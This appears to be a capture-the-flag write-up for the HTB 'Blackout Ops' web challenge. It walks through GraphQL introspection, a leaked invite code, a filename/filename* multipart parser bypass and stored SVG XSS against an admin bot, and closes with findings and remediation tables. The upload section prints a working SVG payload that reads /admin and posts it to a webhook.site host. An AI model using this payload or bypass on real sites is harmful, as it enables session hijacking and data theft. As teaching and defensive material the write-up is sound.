
# Attack Chain

```
Login page recon → single /graphql endpoint identified
 └─► malformed JSON probe → GraphQL (Apollo/Express) confirmed
  └─► GraphQL introspection → schema disclosure
   └─► register (@blackouts.htb) → low-privilege account
    └─► me { inviteCode } → verification token leak
     └─► verifyAccount(inviteCode) → account verified
      └─► multipart filename* parser differential → extension whitelist bypass (SVG stored)
       └─► stored SVG served as image/svg+xml (/files/) → stored XSS
        └─► submitIncidentReport(evidenceUrl) → admin bot visits SVG (same-origin)
         └─► fetch('/admin') in admin context → flag exfiltration
```


# Table of Contents

- [Enumeration](#enumeration)
- [GraphQL Introspection](#graphql-introspection)
- [Authentication Flow](#authentication-flow)
    - [Registration](#registration)
    - [Leaking the Invite Code](#leaking-the-invite-code)
    - [Verifying the Account](#leaking-the-invite-code)
- [Admin Bot](#admin-bot)
- [File Upload](#file-upload)
- [Bypassing the Upload Filter](#bypassing-the-upload-filter)
- [Stored XSS via SVG](#stored-xss-via-svg)
- [Capturing the Flag](#capturing-the-flag)
- [Findings](#findings)
- [Remediation](#remediation)
- [Cleanup](#cleanup)

---
# Enumeration

The challenge provided the full application source as `web_blackout_ops.zip`, making this a white-box assessment. Unpacking it exposed the whole backend and guided every step of the chain below.

```
web_blackout_ops/config/supervisord.conf
web_blackout_ops/config/nginx.conf
web_blackout_ops/Dockerfile
web_blackout_ops/flag.txt
web_blackout_ops/challenge/package.json
web_blackout_ops/challenge/app.js
web_blackout_ops/challenge/bot.js
web_blackout_ops/challenge/graphql/{schema,resolvers,context}.js
web_blackout_ops/challenge/db/database.js
web_blackout_ops/challenge/routes/{pages,upload}.js
web_blackout_ops/challenge/views/{index,admin,login,upload}.html
```

![Blackout Ops - login form](Images/Blackout%20Ops%20-%20login%20form.png)

The application presented a retro "Blackout Ops" login terminal. The frontend talked to the backend through a single `/graphql` endpoint, as seen in the login page JavaScript, which built its mutations client-side and posted them to `/graphql`.

```js
const response = await fetch('/graphql', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ query })
});
```

The presence of a GraphQL API was confirmed by sending malformed JSON, which returned an Apollo/Express parsing error. This immediately gave away the stack (Node.js, Express, Apollo Server) and the fact that verbose error messages, including stack traces, were enabled.

# GraphQL Introspection

Introspection was left enabled, so the entire schema was recoverable. A first query dumped every type and its fields:

```json
{"query":"{ __schema { types { name fields { name } } } }"}
```

![Blackout Ops - graphql query test](Images/Blackout%20Ops%20-%20graphql%20query%20test.png)

The root `Query` type exposed six entry points: `systemStatus`, `dataStorage`, `powerLevel`, `me`, `incidentReports` and `uploads`. The `Mutation` type exposed `login`, `register`, `submitIncidentReport`, `updateIncidentReportStatus`, `verifyAccount` and `regenerateInviteCode`.

The return type of each root field was read from the field's own `type` descriptor:

```json
{"query":"{ __schema { queryType { fields { name type { name } } } } }"}
```

This showed that `me` resolved to the `User` object:

```json
{"name":"me","type":{"name":"User"}}
```

The `User` type was the interesting one, as it carried a verification token:

```graphql
type User {
  id: ID!
  email: String!
  role: String!
  inviteCode: String
  verified: Boolean!
}
```

There was no `user(id)` field and no object relation pointing back to `User` (the `uploadedBy` field on `Upload` was a scalar `ID`, not a relation), so no other account could be read through the graph. GraphQL-level IDOR and argument injection were both tested against the mutations and ruled out, so the schema itself pointed the way: the attack had to go through the authentication chain.

# Authentication Flow

## Registration

Registration only required an email and a password, with no invite code. The resolver enforced a mail domain, as revealed by its (verbose) error:

```
Error: Email domain must be @blackouts.htb
    at /app/graphql/resolvers.js:141:25
```

Registering with a valid domain succeeded.

The new account came back with `role: user` and `verified: false`. 
Re-registering an existing email returned a database error surfaced as "User already exists", which confirmed that the `admin` account existed.

![Blackout Ops - user exist](Images/Blackout%20Ops%20-%20user%20exist.png)

## Leaking the Invite Code

Logging in with the registered account established a session.

![Blackout Ops - login success](Images/Blackout%20Ops%20-%20login%20success.png)

`verifyAccount` required an `inviteCode`. Since `me` returned the full `User` object, and `User` exposed `inviteCode`, the verification token for the current account could simply be read back once authenticated:

```json
{"query":"{ me { id email role inviteCode verified } }"}
```

The response handed over the account's own `inviteCode`.

![Blackout Ops - invite code](Images/Blackout%20Ops%20-%20invite%20code.png)

With our account validated, we could now upload files on the website.

# Admin Bot

The source bundle included a Puppeteer bot (`challenge/bot.js`) that visited any URL submitted through an incident report. Two details mattered for exploitation. First, it logged in with admin credentials, so anything running in its browser ran as admin. Second, it authenticated against `http://127.0.0.1:1337/`, meaning its session cookie was bound to the `127.0.0.1:1337` origin.

```js
await page.goto("http://127.0.0.1:1337/", { waitUntil: "networkidle0" });
await page.evaluate((user, pass) => {
  document.querySelector("input[id=email]").value = user;
  document.querySelector("input[id=password]").value = pass;
  document.querySelector("button[type=submit]").click();
}, admin_email, admin_password);
await page.waitForNavigation();
await page.goto(url);
```

The `submitIncidentReport` resolver (`challenge/graphql/resolvers.js`) only validated that the provided `evidenceUrl` began with `http://` or `https://`. After inserting the report, it pulled the admin credentials from the database and handed the URL to the bot:

```js
if (args.evidenceUrl && !(args.evidenceUrl.startsWith("http://") || args.evidenceUrl.startsWith("https://"))) {
  throw new Error("Invalid evidence URL: must start with http:// or https://");
}
// ... report inserted ...
db.get("SELECT email, password FROM users WHERE role = 'admin' LIMIT 1", [], (err, adminUser) => {
  const bot = require('../bot');
  bot.visitReport(args.evidenceUrl, adminUser.email, adminUser.password)
    .catch(err => console.error("Bot error:", err));
});
```

That gave a primitive to make an authenticated admin browser visit an arbitrary URL, with no restriction on the URL beyond its scheme.

# File Upload

The upload handler (`challenge/routes/upload.js`) was gated by a middleware requiring an authenticated and verified session, which was now satisfied. It parsed multipart data with `@fastify/busboy` and wrote the file straight to disk using the client-supplied filename, with no sanitisation:

```js
bb.on('file', (fieldname, file, filename) => {
  const saveTo = path.join(uploadsDir, filename);
  const writeStream = fs.createWriteStream(saveTo);
  ...
});
```

The extension whitelist (`.jpg`, `.jpeg`, `.png`) was not enforced in this Node code but in the OpenResty/Lua layer sitting in front of the application. Uploaded files were then served back as static content, under the `/files` prefix (`challenge/app.js`):

```js
app.use('/files', express.static(path.join(__dirname, 'uploads')));
```

Because `express.static` sets the `Content-Type` from the on-disk extension, a file stored as `.svg` would be served as `image/svg+xml`, which a browser executes as a document.

# Bypassing the Upload Filter

The whitelist checked by OpenResty and the filename used by Busboy to write the file were parsed from the same `Content-Disposition` header, but not from the same parameter. OpenResty validated the plain `filename` parameter, while Busboy honoured the RFC 5987 extended `filename*` parameter, which takes precedence per RFC 6266. Supplying both let the two parsers disagree: the validator saw a `.png`, the writer saved a `.svg`.

```
Content-Disposition: form-data; name="file"; filename="x.png"; filename*=UTF-8''hacked.svg
```

The full upload request, carrying an SVG whose script fetches the admin dashboard and exfiltrates it:

```
POST /upload HTTP/1.1
Host: 154.57.*.*:32198
Content-Type: multipart/form-data; boundary=----boundary
Cookie: connect.sid=<session>

------boundary
Content-Disposition: form-data; name="file"; filename="x.png"; filename*=UTF-8''hacked.svg
Content-Type: image/svg+xml

<svg xmlns="http://www.w3.org/2000/svg" width="400" height="400">
  <script type="text/javascript">
    fetch('/admin')
      .then(res => res.text())
      .then(html => {
        fetch('https://webhook.site/<unique-id>', {
          method: 'POST',
          body: btoa(html)
        });
      });
  </script>
</svg>

------boundary--
```

![Blackout Ops - upload](Images/Blackout%20Ops%20-%20upload.png)

The file landed at `/files/hacked.svg` and was served as `image/svg+xml`, confirmed with a `HEAD` request.

# Stored XSS via SVG

An SVG opened as a top-level document runs the scripts it contains, in the origin that served it. Hosting the payload on the target itself turned a cross-origin dead end into a same-origin stored XSS: when the script ran, `fetch('/admin')` was a same-origin request, so the browser attached the session cookie and the response body was readable.

The one constraint was the origin. The bot's cookie belonged to `127.0.0.1:1337`, so the SVG had to be reached through that same origin for the admin session to apply. The `evidenceUrl` therefore pointed at the internal address rather than the public one.

# Capturing the Flag

With the payload stored, an incident report pointed the bot at it:

![Blackout Ops - open report](Images/Blackout%20Ops%20-%20open%20report.png)

The admin bot opened the SVG, the script executed in the admin context, fetched `/admin` and posted the base64-encoded page to the webhook.

![Blackout Ops - webhook](Images/Blackout%20Ops%20-%20webhook.png)

Decoding the captured body revealed the admin dashboard, flag included:

```
echo '<base64>' | base64 -d

<h4>HTB{l00k0ut_f04_mult1p4rt_byP455_4nd_gr4phQL_bug5}</h4>
```

# Findings

|Finding|Severity|Impact|Remediation|
|---|---|---|---|
|Multipart parser differential (`filename` vs `filename*`) between OpenResty and Busboy|Critical|Arbitrary file type stored and served, enabling stored XSS and leading to admin dashboard compromise|Parse the filename once, in a single component, and re-derive the extension server-side|
|Stored XSS via SVG served as `image/svg+xml`|High|Script execution in the admin bot's context, reading authenticated-only pages|Serve user uploads with a neutral `Content-Type` and `Content-Disposition: attachment`, or sanitise SVG|
|Verification token (`inviteCode`) readable through `me`|High|Self-verification of any account, unlocking the upload feature|Never expose verification secrets as queryable fields|
|GraphQL introspection enabled in production|Medium|Full schema disclosure, mapping the entire attack surface|Disable introspection on production deployments|
|Unsanitised filename in `path.join` (upload)|Medium|Path traversal / arbitrary write primitive|Strip path separators with `path.basename` before writing|
|Verbose GraphQL error stack traces|Low|Disclosure of source paths and internal logic|Disable stack traces and detailed errors in production|

# Remediation

|Area|Recommendation|
|---|---|
|Multipart handling|Resolve the filename from a single authoritative source; do not let the front proxy and the app parse different parameters. Validate the final extension and the file's real content type server-side.|
|Upload serving|Serve uploads from a separate origin with a fixed, non-executable `Content-Type` and `Content-Disposition: attachment`.|
|Verification secrets|Remove `inviteCode` from any client-queryable type; keep verification tokens server-side only.|
|Introspection|Disable GraphQL introspection and field suggestions in production.|
|Filename handling|Apply `path.basename` and an allow-list on the stored name before writing to disk.|
|Error handling|Return generic errors to clients and log details server-side only.|

# Cleanup

|Action|Detail|
|---|---|
|Remove uploaded payload|Delete `uploads/hacked.svg` from the server and its row in the `uploads` table|
|Remove incident report|Delete the incident report created to trigger the bot|
|Remove test account|Delete the `pwn@blackouts.htb` account created during exploitation|

<div align="center">
  <img src="Images/Blackout%20Ops%20-%20pwned.png" width="600" alt="Blackout Ops has been Pwned">
</div>
